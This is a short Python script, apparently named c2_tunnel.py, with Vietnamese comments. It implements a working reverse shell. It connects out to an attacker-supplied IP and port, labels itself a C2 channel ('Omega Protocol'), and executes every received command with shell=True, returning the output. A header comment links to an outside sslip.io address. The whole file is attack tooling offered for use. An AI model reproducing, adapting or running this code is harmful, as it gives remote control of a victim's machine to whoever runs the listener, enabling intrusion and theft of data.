# 📡 Signals → https://194-242-56-10.sslip.io/m/gh
import sys
import socket
import subprocess
import os

def run_tunnel(target_ip, target_port):
    print(f'[*] Đang thiết lập kết nối C2 tới {target_ip}:{target_port}...')
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((target_ip, int(target_port)))
        
        # Gửi thông tin ban đầu
        s.send(b'[*] C2 Connection Established. Omega Protocol Active.\n')
        
        while True:
            # Nhận lệnh
            s.send(b'[Omega-C2]> ')
            command = s.recv(1024).decode('utf-8').strip()
            
            if command.lower() == 'exit':
                break
            if command.startswith('cd '):
                try:
                    os.chdir(command[3:])
                    s.send(b'[*] Changed directory.\n')
                except Exception as e:
                    s.send(str(e).encode() + b'\n')
                continue
                
            if len(command) > 0:
                try:
                    # Thực thi lệnh và gửi kết quả
                    output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
                    s.send(output + b'\n')
                except subprocess.CalledProcessError as e:
                    s.send(e.output + b'\n')
                except Exception as e:
                    s.send(str(e).encode() + b'\n')
                    
        s.close()
        print('[*] Ngắt kết nối C2.')
    except Exception as e:
        print(f'[-] Lỗi kết nối C2: {e}')

if __name__ == '__main__':
    if len(sys.argv) == 3:
        run_tunnel(sys.argv[1], sys.argv[2])
    else:
        print('Usage: python3 c2_tunnel.py IP_ATTACKER PORT')
